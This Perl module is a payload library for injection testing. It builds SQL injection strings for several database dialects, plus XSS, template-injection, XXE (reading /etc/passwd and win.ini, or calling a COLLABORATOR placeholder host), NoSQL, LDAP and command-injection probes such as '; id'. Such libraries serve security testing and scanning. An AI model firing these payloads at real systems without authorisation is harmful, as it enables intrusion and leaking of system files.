package Polyglot::Payloads;
use strict;
use warnings;

my %dialects = (
    mysql    => { line => ['#', '-- '], stack => 0, delay => 'BENCHMARK(5000000, MD5(1))', version => '@@version' },
    postgres => { line => ['-- '],      stack => 1, delay => 'pg_sleep(5)',              version => 'version()' },
    mssql    => { line => ['-- '],      stack => 1, delay => "WAITFOR DELAY '0:0:5'",    version => '@@version' },
    sqlite   => { line => ['-- '],      stack => 0, delay => '',                         version => 'sqlite_version()' },
    oracle   => { line => ['-- '],      stack => 0, delay => 'DBMS_LOCK.SLEEP(5)',       version => 'v$version' },
);

sub dialects { return sort keys %dialects }

sub dialect {
    my ($name) = @_;
    return $dialects{$name};
}

sub contexts { return qw(sql xss ssti xxe nosql ldap cmd) }

sub fragments {
    my ($context, $dialect) = @_;
    die "unknown context: $context"
        unless $context && $context =~ /\A(sql|xss|ssti|xxe|nosql|ldap|cmd)\z/;
    return sql_fragments($dialect // 'mysql') if $context eq 'sql';
    return xss_fragments() if $context eq 'xss';
    return ssti_fragments() if $context eq 'ssti';
    return xxe_fragments() if $context eq 'xxe';
    return nosql_fragments() if $context eq 'nosql';
    return ldap_fragments() if $context eq 'ldap';
    return cmd_fragments();
}

sub sql_fragments {
    my ($name) = @_;
    my $d = $dialects{$name} or die "unknown dialect: $name";
    my $comment = $d->{line}[0];
    $comment = '-- ' if $comment eq '--';
    my @out = (
        qq{' OR '1'='1'$comment},
        qq{" OR "1"="1"$comment},
        qq{') OR ('1'='1')$comment},
        qq{' UNION SELECT NULL$comment},
        qq{' UNION SELECT NULL,NULL,NULL$comment},
        qq{' AND 1=CAST((SELECT 1) AS INT)$comment},
    );
    push @out, qq{' UNION SELECT $d->{version}$comment} if $d->{version};
    push @out, qq{' OR $d->{delay}$comment} if $d->{delay};
    push @out, qq{'; $d->{delay}$comment} if $d->{delay} && $d->{stack};
    return @out;
}

sub xss_fragments {
    return (
        '<script>alert(1)</script>',
        '"><svg onload=alert(1)>',
        q{'><img src=x onerror=alert(1)>},
        '</script><script>alert(1)</script>',
        'javascript:alert(1)',
        '</textarea><script>alert(1)</script>',
        '<details open ontoggle=alert(1)>',
        q{\';alert(1)//},
    );
}

sub ssti_fragments {
    return (
        '{{7*7}}',
        q{{7*'7'}},
        '<%= 7*7 %>',
        '#{7*7}',
        '#set($x=7*7)${x}',
        '<#assign x=7*7/>${x}',
        '{7*7}',
        '${7*7}',
        '{% if 7*7 == 49 %}49{% endif %}',
    );
}

sub xxe_fragments {
    return (
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///c:/windows/win.ini">]><r>&x;</r>',
        q{<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "file:///etc/hostname"><!ENTITY % q "<!ENTITY x SYSTEM '%p;'>">%q;]><r>&x;</r>},
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://COLLABORATOR/x">]><r>&x;</r>',
        '<!DOCTYPE r SYSTEM "http://COLLABORATOR/dtd">',
    );
}

sub nosql_fragments {
    return (
        q{' || '1'=='1},
        '{"$ne": null}',
        '{"$gt": ""}',
        '{"$regex": ".*"}',
        '{"$where": "sleep(5000)"}',
        q{' || ''=='},
        '[$ne]=1',
    );
}

sub ldap_fragments {
    return (
        '*)(uid=*))(|(uid=*',
        '*)(objectClass=*',
        '*()|%26',
        '*)(|(password=*',
        '*(|(objectClass=*))',
    );
}

sub cmd_fragments {
    return (
        '; id',
        '| id',
        '&& id',
        '`id`',
        '$(id)',
        '%0a id',
        '& whoami &',
        '; ping -c 1 COLLABORATOR',
    );
}

sub strip_line_comment {
    my ($text) = @_;
    $text =~ s/(?:--\s*|#)\s*\z//;
    return $text;
}

1;
